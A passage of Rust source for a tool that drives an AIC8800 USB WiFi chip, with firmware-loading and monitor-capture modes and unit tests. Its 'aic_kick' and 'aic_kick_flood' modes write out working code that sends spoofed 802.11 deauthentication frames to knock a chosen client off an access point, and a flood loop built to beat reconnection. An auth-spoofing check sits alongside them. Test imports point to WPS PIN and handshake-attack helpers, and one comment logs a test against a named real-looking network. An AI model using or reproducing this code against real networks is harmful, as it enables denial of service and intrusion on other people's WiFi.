            Ok(Some(c)) => println!("[tx] auth: TXDONE={} status={}", c.tx_done(), c.status),
            Ok(None) => println!("[tx] auth: sin CFM"),
            Err(e) => println!("[tx] auth: ERR {e}"),
        }
        let mut db = vec![0u8; RX_URB_BUF];
        let (mut auth_rsp, mut to_sa, mut shown) = (0u32, 0u32, 0u32);
        let dl = Instant::now() + Duration::from_secs(4);
        while Instant::now() < dl {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n,
                Err(_) => continue,
            };
            for (rf, _) in rx_frames(&db, n) {
            let st = (rf.fc >> 4) & 0xf;
            if (rf.fc & 0x0c) != 0 || st != 11 || rf.a2 != bssid {
                continue;
            }
            auth_rsp += 1;
            if rf.a1 == sa { to_sa += 1; }
            if shown < 6 {
                shown += 1;
                println!("  [rx] auth rsp a1={} a2={} len={}",
                    mac_str(&rf.a1), mac_str(&rf.a2), rf.len);
            }
            }
        }
        println!("AIC_AUTHSPOOF_RESULT auth_rsp={auth_rsp} to_sa={to_sa}");
        if to_sa > 0 {
            println!("AUTH-SPOOF CONFIRMADO: el AP respondio a SA={} -> el frame salio al aire con SA falsificada.", mac_str(&sa));
        } else if auth_rsp > 0 {
            println!("AUTH-SPOOF PARCIAL: el AP respondio, pero NO a SA={} (el firmware sustituyo la SA).", mac_str(&sa));
        } else {
            println!("AUTH-SPOOF NO: el AP no respondio al auth (frame no transmitido o filtrado).");
        }
        return;
    }
    // Deauth bidireccional (estilo aireplay): A) AP->cliente, B) cliente->AP,
    // C) broadcast desde el AP. Mas robusto que solo AP->cliente. Mide tambien
    // el mayor silencio del cliente (posible desconexion aunque se pierda el
    // frame de re-asociacion).
    if md == "aic_kick" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_kick <BSSID> <freq> <client> [count] [reason] [observe]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let Some(client) = std::env::args().nth(4).and_then(|s| parse_mac(&s)) else {
            println!("aic_kick: invalid client MAC");
            return;
        };
        let count: u32 = std::env::args().nth(5).and_then(|s| s.parse().ok()).unwrap_or(10);
        let reason: u16 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(1);
        let observe: u64 = std::env::args().nth(7).and_then(|s| s.parse().ok()).unwrap_or(25);
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        println!("AIC_KICK bssid={} client={} freq={freq} count={count} reason={reason} observe={observe}s",
            mac_str(&bssid), mac_str(&client));
        let status = AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ;
        let f_ap2cli = build_aic_mgmt_frame(0x00C0, client, bssid, bssid, &reason.to_le_bytes());
        let f_cli2ap = build_aic_mgmt_frame(0x00C0, bssid, client, bssid, &reason.to_le_bytes());
        let f_bcast  = build_aic_mgmt_frame(0x00C0, [0xff; 6], bssid, bssid, &reason.to_le_bytes());
        let mut sent = 0u32;
        for i in 0..count {
            for (label, frame) in [("AP->CLI", &f_ap2cli), ("CLI->AP", &f_cli2ap), ("BCAST", &f_bcast)] {
                let pkt = build_aic_data_packet(frame, vif, 0xFF, status, TXU_CNTRL_MGMT);
                match send_aic_data(&h, &pkt, false) {
                    Ok(_) => sent += 1,
                    Err(e) => println!("[{i}] {label} ERR {e}"),
                }
                std::thread::sleep(Duration::from_millis(15));
            }
        }
        println!("AIC_KICK sent={sent} frames en {count} rondas");
        let mut db = vec![0u8; RX_URB_BUF];
        let (mut frames, mut data, mut assoc, mut auth, mut probes) = (0u32, 0u32, 0u32, 0u32, 0u32);
        let mut last_seen: Option<Instant> = None;
        let mut max_gap = 0u64;
        let dl = Instant::now() + Duration::from_secs(observe);
        while Instant::now() < dl {
            let n = match h.read_bulk(ep_in(), &mut db, Duration::from_millis(300)) {
                Ok(n) => n,
                Err(_) => continue,
            };
            for (rf, _) in rx_frames(&db, n) {
            if !(rf.a1 == client || rf.a2 == client) {
                continue;
            }
            let now = Instant::now();
            if let Some(prev) = last_seen {
                let gap = now.duration_since(prev).as_millis() as u64;
                if gap > max_gap { max_gap = gap; }
            }
            last_seen = Some(now);
            frames += 1;
            let ft = (rf.fc >> 2) & 3;
            let st = (rf.fc >> 4) & 0xf;
            if ft == 2 { data += 1; }
            if ft == 0 && (st == 0 || st == 2) && rf.a2 == client && rf.a1 == bssid {
                assoc += 1;
                println!("  [rx] {} assoc/reassoc (st={st}) -> AP {}", mac_str(&client), mac_str(&bssid));
            }
            if ft == 0 && st == 11 && rf.a2 == client {
                auth += 1;
                println!("  [rx] {} auth (st=11) -> {}", mac_str(&client), mac_str(&rf.a1));
            }
            if ft == 0 && st == 4 && rf.a2 == client {
                probes += 1;
            }
            }
        }
        println!("AIC_KICK_RESULT client={} frames={frames} data={data} assoc={assoc} auth={auth} probes={probes} max_gap_ms={max_gap}",
            mac_str(&client));
        if assoc > 0 || auth > 0 {
            println!("KICK CONFIRMADO: {} se desconecto y reconecto (assoc/auth observados)", mac_str(&client));
        } else if max_gap > 2000 {
            println!("KICK PROBABLE: {} tuvo un silencio de {max_gap} ms (posible desconexion)", mac_str(&client));
        } else {
            println!("KICK SIN EFECTO: {} siguio activo sin reconexion visible", mac_str(&client));
        }
        return;
    }
    // Flood de deauth sostenido (AP->cliente, cliente->AP, broadcast) durante N s,
    // leyendo RX entre rafagas. Sirve para vencer la re-conexion rapida del cliente.
    if md == "aic_kick_flood" {
        let bssid = std::env::args().nth(2).and_then(|s| parse_mac(&s));
        let Some(bssid) = bssid else {
            println!("usage: aic_fw.exe aic_kick_flood <BSSID> <freq> <client> [flood_secs] [reason] [tail_secs]");
            return;
        };
        let freq: u16 = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(5180);
        let Some(client) = std::env::args().nth(4).and_then(|s| parse_mac(&s)) else {
            println!("aic_kick_flood: invalid client MAC");
            return;
        };
        let flood_secs: u64 = std::env::args().nth(5).and_then(|s| s.parse().ok()).unwrap_or(10);
        let reason: u16 = std::env::args().nth(6).and_then(|s| s.parse().ok()).unwrap_or(1);
        let tail_secs: u64 = std::env::args().nth(7).and_then(|s| s.parse().ok()).unwrap_or(10);
        let Some(vif) = start_monitor_vif(&h, &mut buf) else { return; };
        if !set_monitor_channel(&h, &mut buf, freq) {
            println!("monitor channel {freq} MHz: configuration failed");
            return;
        }
        println!("AIC_KICK_FLOOD bssid={} client={} freq={freq} flood={flood_secs}s tail={tail_secs}s reason={reason}",
            mac_str(&bssid), mac_str(&client));
        let status = AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ;
        let f_ap2cli = build_aic_mgmt_frame(0x00C0, client, bssid, bssid, &reason.to_le_bytes());
        let f_cli2ap = build_aic_mgmt_frame(0x00C0, bssid, client, bssid, &reason.to_le_bytes());
        let f_bcast  = build_aic_mgmt_frame(0x00C0, [0xff; 6], bssid, bssid, &reason.to_le_bytes());
        let mut db = vec![0u8; RX_URB_BUF];
        let (mut sent, mut data, mut assoc, mut auth, mut probes) = (0u32, 0u32, 0u32, 0u32, 0u32);
        let mut last_seen: Option<Instant> = None;
        let mut max_gap = 0u64;
        let drain = |h: &DeviceHandle<Context>, db: &mut [u8], ms: u64,
                         data: &mut u32, assoc: &mut u32, auth: &mut u32, probes: &mut u32,
                         last_seen: &mut Option<Instant>, max_gap: &mut u64| {
            let rd_end = Instant::now() + Duration::from_millis(ms);
            while Instant::now() < rd_end {
                let n = match h.read_bulk(ep_in(), db, Duration::from_millis(50)) {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                for (rf, _) in rx_frames(db, n) {
                if !(rf.a1 == client || rf.a2 == client) { continue; }
                let now = Instant::now();
                if let Some(prev) = *last_seen {
                    let gap = now.duration_since(prev).as_millis() as u64;
                    if gap > *max_gap { *max_gap = gap; }
                }
                *last_seen = Some(now);
                let ft = (rf.fc >> 2) & 3;
                let st = (rf.fc >> 4) & 0xf;
                if ft == 2 { *data += 1; }
                if ft == 0 && (st == 0 || st == 2) && rf.a2 == client && rf.a1 == bssid {
                    *assoc += 1;
                    println!("  [rx] {} assoc/reassoc (st={st}) -> AP {}", mac_str(&client), mac_str(&bssid));
                }
                if ft == 0 && st == 11 && rf.a2 == client {
                    *auth += 1;
                    println!("  [rx] {} auth (st=11) -> {}", mac_str(&client), mac_str(&rf.a1));
                }
                if ft == 0 && st == 4 && rf.a2 == client { *probes += 1; }
                }
            }
        };
        let flood_end = Instant::now() + Duration::from_secs(flood_secs);
        while Instant::now() < flood_end {
            for frame in [&f_ap2cli, &f_cli2ap, &f_bcast] {
                let pkt = build_aic_data_packet(frame, vif, 0xFF, status, TXU_CNTRL_MGMT);
                if send_aic_data(&h, &pkt, false).is_ok() { sent += 1; }
            }
            drain(&h, &mut db, 120, &mut data, &mut assoc, &mut auth, &mut probes,
                  &mut last_seen, &mut max_gap);
        }
        println!("AIC_KICK_FLOOD fase1 sent={sent} data={data} assoc={assoc} auth={auth} probes={probes}");
        // cola: dejar de atacar y observar si reconecta
        let tail_end = Instant::now() + Duration::from_secs(tail_secs);
        while Instant::now() < tail_end {
            drain(&h, &mut db, 200, &mut data, &mut assoc, &mut auth, &mut probes,
                  &mut last_seen, &mut max_gap);
        }
        println!("AIC_KICK_FLOOD_RESULT sent={sent} data={data} assoc={assoc} auth={auth} probes={probes} max_gap_ms={max_gap}");
        if assoc > 0 || auth > 0 {
            println!("FLOOD CONFIRMADO: {} se desconecto y reconecto durante el ataque", mac_str(&client));
        } else if data == 0 && probes > 0 {
            println!("FLOOD PROBABLE: {} no envio datos y estuvo escaneando (desconectado)", mac_str(&client));
        } else {
            println!("FLOOD SIN EFECTO CLARO: {} siguio con datos (data={data})", mac_str(&client));
        }
        return;
    }
    if md == "monmulti" {
        let raw = std::env::args().nth(2).unwrap_or_else(|| "2412,2437,5180".to_string());
        let mut freqs = Vec::new();
        for value in raw.split(',') {
            match value.parse::<u16>() {
                Ok(freq) => freqs.push(freq),
                Err(_) => {
                    println!("invalid monitor frequency: {value}");
                    return;
                }
            }
        }
        if freqs.is_empty() {
            println!("usage: aic_fw.exe monmulti <freq,freq,...> [seconds_per_channel]");
            return;
        }
        let sec = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(12u64);
        let pcap = std::env::args().nth(4);
        let (n, listened) = monitor_multi_p(&h, &mut buf, &freqs, sec, pcap.as_deref());
        println!("monitor multi: {} frames across {} listened channels (de {} pedidas)", n, listened, freqs.len());
        return;
    }
    if md == "mon" {
        let freq = std::env::args().nth(2).and_then(|s| s.parse().ok()).unwrap_or(2412u16);
        let sec = std::env::args().nth(3).and_then(|s| s.parse().ok()).unwrap_or(12u64);
        let pcap = std::env::args().nth(4);
        let n = monitor_p(&h, &mut buf, freq, sec, pcap.as_deref());
        println!("monitor: {} frames", n);
        return;
    }

    // Firmware load mode: aic_fw.exe fwload [path] [base_addr]
    if md == "fwload" {
        let path = std::env::args().nth(2).unwrap_or_default();
        let base_addr: u32 = std::env::args().nth(3).and_then(|s| u32::from_str_radix(s.trim_start_matches("0x"), 16).ok())
            .unwrap_or(0x00120000);
        if path.is_empty() {
            println!("usage: aic_fw.exe fwload <path> [base_addr_hex]");
            return;
        }
        let data = std::fs::read(&path).expect("read firmware file");
        println!("loaded {} bytes from {}", data.len(), path);
        // USB reset to trigger ROM bootloader
        let _ = h.reset();
        std::thread::sleep(std::time::Duration::from_secs(2));
        let _ = h.clear_halt(ep_out());
        let _ = h.clear_halt(ep_in());
        println!("reset done");
        if !upload_fw(&h, &mut buf, &data, base_addr) {
            return;
        }
        let _ = start_app(&h, &mut buf, base_addr);
        println!("firmware boot attempted");
        return;
    }

    // Modo boot: se autorrepara. Si estamos en firmware (8D83) con el firmware
    // muerto, resetea el chip para volver a ROM (8D80), sube el LMAC y lo
    // arranca. Sin UAC ni desenchufar: el reset USB re-ejecuta el boot ROM.
    // aic_fw.exe boot <fmacfw.bin> [base_hex]
    if md == "boot" {
        let path = std::env::args().nth(2)
            .or_else(|| std::env::var("AIC_FMACFW").ok())
            .unwrap_or_default();
        let base_addr: u32 = std::env::args().nth(3)
            .and_then(|s| u32::from_str_radix(s.trim_start_matches("0x"), 16).ok())
            .unwrap_or(FW_FMAC_BASE);
        if path.is_empty() {
            println!("usage: aic_fw.exe boot <fmacfw.bin> [base_hex]   (o env AIC_FMACFW)");
            return;
        }
        println!("  PID inicial = {found_pid:#06x}");
        if found_pid == PID_ROM {
            // Ya estamos en el bootloader: usamos ESTE handle (WinUSB no admite
            // un segundo open del mismo dispositivo).
            println!("  ya en ROM 8D80, sin reset");
            if !rom_boot(&h, &path, base_addr) { return; }
            drop(h);
        } else {
            println!("  reseteando el chip para volver al boot ROM (8D80)...");
            let _ = h.reset();
            drop(h);
            let mut rom: Option<DeviceHandle<Context>> = None;
            for _ in 0..14 {
                std::thread::sleep(Duration::from_millis(700));
                if let Some((nh, pid)) = open_any() {
                    if pid == PID_ROM { rom = Some(nh); break; }
                }
            }
            let hr = match rom {
                Some(x) => x,
                None => {
                    println!("  no ha aparecido 8D80 (ROM). Hace falta power-cycle fisico de la antena.");
                    return;
                }
            };
            println!("  ROM 8D80 enganchado -> subiendo firmware");
            if !rom_boot(&hr, &path, base_addr) { return; }
            drop(hr);
        }
        println!("  esperando re-enumeracion a 8D83...");
        for _ in 0..20 {
            std::thread::sleep(Duration::from_secs(1));
            if let Some((nh, pid)) = open_any() {
                println!("  ahora PID = {pid:#06x}{}", if pid == PID_FW { " -> FIRMWARE VIVO" } else { "" });
                if pid == PID_FW {
                    let mut b = [0u8; 1024];
                    if let Some(v) = mem_read(&nh, &mut b, REG_CHIP_ID) {
                        println!("  IPC vivo: chip_id_reg=0x{v:08x}");
                    } else {
                        println!("  IPC mudo tras arrancar (firmware no atiende rwnx)");
                    }
                }
                break;
            }
        }
        return;
    }

    // Modo ROM: subir el firmware LMAC y arrancarlo (lo que hacia aicloadfw).
    // Solo funciona con el chip en PID 8D80 (bootloader); en 8D83 el bulk muere.
    // aic_fw.exe rom <fmacfw.bin> [base_hex]
    if md == "rom" {
        if found_pid != PID_ROM {
            println!("AVISO: PID {found_pid:#06x} no es el bootloader (8D80); el bulk dara timeout.");
        }
        let path = std::env::args().nth(2)
            .or_else(|| std::env::var("AIC_FMACFW").ok())
            .unwrap_or_default();
        let base_addr: u32 = std::env::args().nth(3)
            .and_then(|s| u32::from_str_radix(s.trim_start_matches("0x"), 16).ok())
            .unwrap_or(FW_FMAC_BASE);
        if path.is_empty() {
            println!("usage: aic_fw.exe rom <fmacfw.bin> [base_hex]   (o env AIC_FMACFW)");
            return;
        }
        if !rom_boot(&h, &path, base_addr) { return; }
        println!("  START_APP ok -> el chip debe re-enumerar como 8D83");
        return;
    }

    // Test: DBG_MEM_READ (id 1024) - should respond if firmware is loaded
    println!("--- Testing DBG_MEM_READ ---");
    if let Some(p) = send_c(&h, &mut buf, "DBG_MEM_READ", 1024, TASK_DBG, &0x40500000u32.to_le_bytes(),
                 1025, 2000) {
        println!("  DBG_MEM_READ response: {:?}", &p[..p.len().min(16)]);
    } else {
        println!("  DBG_MEM_READ: no response (firmware not loaded?)");
    }

    // Test: MM_GET_FW_VERSION
    println!("--- Testing MM_GET_FW_VERSION ---");
    if let Some(p) = send_c(&h, &mut buf, "MM_GET_FW_VERSION", MM_GET_FW_VERSION_REQ, TASK_MM, &[],
                 MM_GET_FW_VERSION_REQ + 1, 2000) {
        let l = (*p.first().unwrap_or(&0) as usize).min(63).min(p.len().saturating_sub(1));
        println!("  fw_version = {:?}", String::from_utf8_lossy(&p[1..1 + l]));
    } else {
        println!("  MM_GET_FW_VERSION: no response (firmware not loaded?)");
    }

    println!("\nAIC8800: If no responses above, firmware is not loaded.");
    println!("Procedure: 1) Power cycle, 2) Load vendor driver, 3) Rebind to WinUSB");
}

#[cfg(test)]
mod tests {
    use super::{WpsAttemptReport, PinAttemptOutcome, CFG_DEV_PWD_AUTH_FAILURE, retry_inconclusive, build_wps_assoc_req_ie_full, select_wps_assoc_ie, keep_assoc_status, wps_response_timeout, wps_should_retry_inconclusive, wps_m2d_retry_should_continue};
    use std::time::Duration;
    use super::{
        build_msg, build_monitor_params, build_me_config_params, build_me_chan_config_params,
        build_txpwr_lvl_v3_params, build_start_params, build_coex_params,
        build_scanu_39ch_params,
        MM_RESET_REQ, MM_RESET_CFM, MM_START_REQ, MM_START_CFM, MM_VERSION_REQ, MM_VERSION_CFM,
        MM_ADD_IF_REQ, MM_ADD_IF_CFM, MM_SET_COEX_REQ, MM_SET_COEX_CFM,
        MM_SET_RF_CALIB_REQ, MM_SET_RF_CALIB_CFM, MM_GET_MAC_ADDR_REQ, MM_GET_MAC_ADDR_CFM,
        MM_SET_TXPWR_IDX_LVL_REQ, MM_SET_TXPWR_IDX_LVL_CFM,
        MM_SET_STACK_START_REQ, MM_SET_STACK_START_CFM,
        MM_GET_FW_VERSION_REQ, MM_GET_FW_VERSION_CFM,
        needs_zero_packet, parse_cfg_cfm, preferred_bulk_out, DRV_TASK_ID,
        ME_CONFIG_MONITOR_REQ, ME_CONFIG_REQ, ME_CONFIG_CFM, ME_CHAN_CONFIG_REQ,
        ME_CHAN_CONFIG_CFM, SCANU_START_REQ, AIC_TXDESC_LEN, build_aic_txdesc, build_aic_data_packet,
        build_aic_deauth_frame, build_aic_probe_req, build_aic_action_frame, parse_mac,
        TXU_CNTRL_MGMT, TXU_CNTRL_MGMT_ROBUST, AIC_HWQ_VO, AIC_TXSTATUS_FIXED_RATE,
        AIC_TXSTATUS_NEED_CFM, AIC_RATE_6M_20MHZ, parse_aic_tx_cfm, MON_M, wps_tx_status,
        rsn_caps, rsn_akms, eapol_key_kind, target_m1_m2_observed, peer_candidate, pick_targets,
        wps_pin_checksum, dh_pubkey, dh_shared, wps_attr, wps_parse_tlvs, wps_attr_get, wps_kdf,
        rx_frames, urb_packet_at, RX_HRL,
        build_wps_assoc_req_ie_enrollee, build_aic_assoc_req_wps_ie, wps_ie_payload,
        seq_ctl_for, build_aic_eap_frame, build_aic_eapol_start,
    };

    #[test]
    fn d80_prefers_ipc_ep2_over_ep1() {
        assert_eq!(
            preferred_bulk_out(Some((0x01, 512)), Some((0x02, 512)), Some((0x01, 512))),
            (0x02, 512)
        );
    }

    #[test]
    fn d80_falls_back_to_first_out_when_ep1_is_absent() {
        assert_eq!(preferred_bulk_out(None, None, Some((0x02, 512))), (0x02, 512));
    }

    #[test]
    fn d80_rom_uses_its_only_bulk_out_endpoint() {
        assert_eq!(preferred_bulk_out(None, None, Some((0x01, 512))), (0x01, 512));
    }

    // Medido 2026-12-09 (vodafoneDEB0_5G CH48): el AP tenía un cliente activo y
    // aun así `candidates=0`, porque solo se contaban tramas Data: de ese
    // cliente solo llegaban sus 2928 BlockAck (el data unicast se perdía por no
    // recorrer los URBs agregados, corregido en `RxFrames`).
    #[test]
    fn control_and_mgmt_frames_prove_client() {
        let ap: [u8; 6] = [0xac, 0x3b, 0x77, 0x87, 0xde, 0xb7];
        let sta: [u8; 6] = [0xcc, 0xb1, 0x1a, 0x0b, 0xf8, 0xb4];
        let bc: [u8; 6] = [0xff; 6];
        const BLOCK_ACK: u16 = 0x0094; // type 1 (control), subtype 9
        // BlockAck del AP a la STA (a1=STA, a2=AP) -> cliente a1.
        assert_eq!(peer_candidate(BLOCK_ACK, sta, ap, ap, ap), Some(sta));
        // BlockAck de la STA al AP (a1=AP, a2=STA) -> cliente a2.
        assert_eq!(peer_candidate(BLOCK_ACK, ap, sta, ap, ap), Some(sta));
        // BlockAck entre otras dos MACs del canal -> no es cliente del AP.
        assert_eq!(peer_candidate(BLOCK_ACK, [2, 1, 2, 3, 4, 5], [2, 1, 2, 3, 4, 6], [0; 6], ap), None);
        // Auth (0x00b0) y assoc request (0x0000) del STA al AP.
        assert_eq!(peer_candidate(0x00b0, ap, sta, ap, ap), Some(sta));
        assert_eq!(peer_candidate(0x0000, ap, sta, ap, ap), Some(sta));
        // Beacon (0x0080) no prueba cliente.
        assert_eq!(peer_candidate(0x0080, bc, ap, ap, ap), None);
        // Data broadcast re-emitida por el AP (a1=ff, a2=AP): no inventa cliente.
        assert_eq!(peer_candidate(0x0208, bc, ap, sta, ap), None);
        // Data ToDS del STA al AP (a1=AP, a2=STA): sí.
        assert_eq!(peer_candidate(0x0108, ap, sta, bc, ap), Some(sta));
    }

    // ── RX agregado a nivel USB (`aicwf_process_rxframes`) ──────────────────
    fn frame_with(fc: u16, a1: [u8; 6], a2: [u8; 6], extra: usize) -> Vec<u8> {
        let mut f = vec![0u8; 24 + extra];
        f[0..2].copy_from_slice(&fc.to_le_bytes());
        f[4..10].copy_from_slice(&a1);
        f[10..16].copy_from_slice(&a2);
        f
    }

    /// Paquete de datos dentro de un URB: cabecera USB 4 B + hw_rxhdr hasta
    /// `RX_HRL` + trama 802.11.
    fn rx_data_pkt(urb: &mut Vec<u8>, frame: &[u8]) {
        urb.extend_from_slice(&(frame.len() as u16).to_le_bytes());
        urb.push(0x01); // USB_TYPE_DATA
        urb.push(0);
        urb.extend_from_slice(&[0u8; RX_HRL - 4]);
        urb.extend_from_slice(frame);
    }

    /// Paquete de configuración dentro de un URB: cabecera USB 4 B + payload
    /// alineado a 4 B (el driver avanza `4 + roundup(len, 4)`).
    fn rx_cfg_pkt(urb: &mut Vec<u8>, payload: &[u8]) {
        let mut padded = payload.to_vec();
        while padded.len() % 4 != 0 { padded.push(0); }
        urb.extend_from_slice(&(payload.len() as u16).to_le_bytes());
        urb.push(0x11); // USB_TYPE_CFG_CMD_RSP
        urb.push(0);
        urb.extend_from_slice(&padded);
    }

    #[test]
    fn rx_walks_every_packet_of_an_aggregated_urb() {
        let ap: [u8; 6] = [0xac, 0x3b, 0x77, 0x87, 0xde, 0xb7];
        let sta: [u8; 6] = [0xcc, 0xb1, 0x1a, 0x0b, 0xf8, 0xb4];
        let f1 = frame_with(0x0108, ap, sta, 40); // data ToDS del STA al AP
        let f2 = frame_with(0x0094, ap, sta, 4); // BlockAck
        let f3 = frame_with(0x0080, [0xff; 6], ap, 80); // beacon
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &f1);
        rx_data_pkt(&mut urb, &f2);
        rx_data_pkt(&mut urb, &f3);
        let got: Vec<_> = rx_frames(&urb, urb.len()).collect();
        assert_eq!(got.len(), 3);
        assert_eq!(got[0].0.a2, sta);
        assert_eq!(got[1].0.fc, 0x0094);
        assert_eq!(got[2].1, &f3[..]);
    }

    #[test]
    fn rx_skips_config_packets_and_counts_them() {
        let ap: [u8; 6] = [0xac, 0x3b, 0x77, 0x87, 0xde, 0xb7];
        let sta: [u8; 6] = [0xcc, 0xb1, 0x1a, 0x0b, 0xf8, 0xb4];
        let mut urb = Vec::new();
        rx_cfg_pkt(&mut urb, &[0x11; 17]);
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], ap, 10));
        rx_cfg_pkt(&mut urb, &[0x22; 8]);
        rx_data_pkt(&mut urb, &frame_with(0x0108, ap, sta, 10));
        let mut it = rx_frames(&urb, urb.len());
        let mut data = 0;
        while it.next().is_some() { data += 1; }
        assert_eq!(data, 2);
        assert_eq!(it.cfg, 2);
        assert_eq!(it.truncated, 0);
    }

    #[test]
    fn rx_stops_at_truncated_tail_instead_of_garbage() {
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], [0xac; 6], 10));
        // Cola: la cabecera dice 400 B pero solo quedan 3.
        urb.extend_from_slice(&400u16.to_le_bytes());
        urb.push(0x01);
        urb.push(0);
        let mut it = rx_frames(&urb, urb.len());
        assert!(it.next().is_some());
        assert!(it.next().is_none());
        assert_eq!(it.truncated, 1);
    }

    #[test]
    fn rx_stops_on_zero_padding() {
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], [0xac; 6], 10));
        urb.extend_from_slice(&[0u8; 64]); // padding final del URB
        assert_eq!(rx_frames(&urb, urb.len()).count(), 1);
    }

    #[test]
    fn rx_skips_short_frames_and_keeps_walking() {
        // ACK (10 B < 24) entre dos tramas válidas: se salta (short+=1) sin
        // perder la siguiente (esa era la ceguera de cont.67).
        let ap: [u8; 6] = [0xac; 6];
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], ap, 10));
        rx_data_pkt(&mut urb, &frame_with(0x0011, ap, [0xcc; 6], 0)[..10]);
        rx_data_pkt(&mut urb, &frame_with(0x0850, [0xff; 6], ap, 10));
        let mut it = rx_frames(&urb, urb.len());
        assert!(it.next().is_some());
        assert!(it.next().is_some());
        assert!(it.next().is_none());
        assert_eq!(it.short, 1);
    }

    #[test]
    fn rx_two_byte_tail_does_not_panic() {
        // Cola de 2 B: antes se leía db[off+2] fuera de lo recibido.
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], [0xac; 6], 10));
        urb.extend_from_slice(&24u16.to_le_bytes());
        let mut it = rx_frames(&urb, urb.len());
        assert!(it.next().is_some());
        assert!(it.next().is_none());
        assert!(it.next().is_none()); // idempotente: no recount ni panic
        assert_eq!(it.truncated, 1);
    }

    #[test]
    fn urb_packet_at_walks_data_then_cfg() {
        let mut urb = Vec::new();
        rx_data_pkt(&mut urb, &frame_with(0x0080, [0xff; 6], [0xac; 6], 10));
        let first_len = urb.len();
        rx_cfg_pkt(&mut urb, &[0x11; 12]);
        let (pkt, adv) = urb_packet_at(&urb, 0).expect("primer paquete");
        assert_eq!(pkt.len(), first_len);
        assert_eq!(adv, first_len);
        let (pkt2, adv2) = urb_packet_at(&urb, adv).expect("segundo paquete");
        assert_eq!(pkt2[2] & 0x10, 0x10);
        assert_eq!(adv + adv2, urb.len());
        assert!(urb_packet_at(&urb, urb.len()).is_none());
    }

    #[test]
    fn command_framing_matches_vendor_capture() {
        assert_eq!(
            build_msg(0x0073, 0, DRV_TASK_ID, &[1, 0, 0, 0]),
            [
                0x10, 0x00, 0x11, 0x00, 0, 0, 0, 0, 0x73, 0, 0, 0, 0x64, 0,
                0x04, 0, 1, 0, 0, 0,
            ]
        );
    }

    #[test]
    fn task_message_ids_include_the_task_base() {
        assert_eq!(ME_CONFIG_MONITOR_REQ, 0x1411);
        assert_eq!(ME_CONFIG_MONITOR_REQ + 1, 0x1412);
        assert_eq!(ME_CONFIG_REQ, 0x1400);
        assert_eq!(ME_CONFIG_CFM, 0x1401);
        assert_eq!(ME_CHAN_CONFIG_REQ, 0x1402);
        assert_eq!(ME_CHAN_CONFIG_CFM, 0x1403);
        assert_eq!(SCANU_START_REQ, 0x1000);

        let msg = build_msg(ME_CONFIG_MONITOR_REQ, 5, DRV_TASK_ID, &[]);
        assert_eq!(&msg[8..10], &[0x11, 0x14]);
    }

    #[test]
    fn me_config_layout_matches_lmac_structs() {
        let p = build_me_config_params();
        assert_eq!(p.len(), 112);
        // ht_cap@0
        assert_eq!(&p[0..2], &[0x63, 0x09]);
        assert_eq!(p[2], 0x1f);
        assert_eq!(&p[3..19], &[
            0xff, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x96, 0x00, 0x01, 0x00, 0x00, 0x00,
        ]);
        // vht_cap@32
        assert_eq!(&p[32..36], &0x0399_7131u32.to_le_bytes());
        assert_eq!(&p[36..38], &0xfffeu16.to_le_bytes());
        assert_eq!(&p[38..40], &390u16.to_le_bytes());
        assert_eq!(&p[40..42], &0xfffeu16.to_le_bytes());
        assert_eq!(&p[42..44], &390u16.to_le_bytes());
        // he_cap@44: mac_cap_info@44..50, phy_cap_info@50..61, pad@61,
        // mcs_supp@62..74, ppe_thres@74..99, pad@99.
        assert_eq!(p[46], 0x02);
        assert_eq!(&p[50..61], &[0x06, 0xe0, 0x2b, 0x58, 0x0d, 0xc0, 0xcf, 0x00, 0x02, 0x30, 0x00]);
        assert_eq!(&p[62..64], &0xfffeu16.to_le_bytes());
        assert_eq!(&p[64..66], &0xfffeu16.to_le_bytes());
        assert_eq!(&p[66..74], &[0xff; 8]);
        assert_eq!(&p[74..78], &[0x38, 0x1c, 0xc7, 0x01]);
        assert_eq!(&p[99..112], &[0, 0xe8, 0x03, 2, 1, 1, 1, 0, 1, 1, 0, 0, 0]);
    }

    #[test]
    fn me_chan_config_lists_linux_channels() {
        let p = build_me_chan_config_params();
        assert_eq!(p.len(), 254);
        assert_eq!(p[252], 14);
        assert_eq!(p[253], 25);
        // 2.4G: primer y último canal; stride 6 con band 0 y tx_power 30
        // (chan_to_fw_pwr(CHAN.max_power=30) en Linux, CONFIG_POWER_LIMIT=n).
        assert_eq!(&p[0..2], &2412u16.to_le_bytes());
        assert_eq!(p[2], 0);
        assert_eq!(p[3], 0);
        assert_eq!(p[4], 30);
        let last24 = 13 * 6;
        assert_eq!(&p[last24..last24 + 2], &2484u16.to_le_bytes());
        assert_eq!(p[last24 + 4], 30);
        // 5G arranca en 84: 5180 y termina en 5825 (25º en 84+24*6).
        assert_eq!(&p[84..86], &5180u16.to_le_bytes());
        assert_eq!(p[86], 1);
        assert_eq!(p[88], 30);
        let last5 = 84 + 24 * 6;
        assert_eq!(&p[last5..last5 + 2], &5825u16.to_le_bytes());
        assert_eq!(p[last5 + 4], 30);
        // Entrada 26+ (resto del array de 28) queda a cero.
        assert!(p[last5 + 6..252].iter().all(|&b| b == 0));
    }

    #[test]
    fn bring_up_constants_match_linux_lmac_ids() {
        // Enums de MM en lmac_msg.h (TASK_MM=0 base). Un id equivocado
        // descarta el CFM en send_c y deja el init a medias.
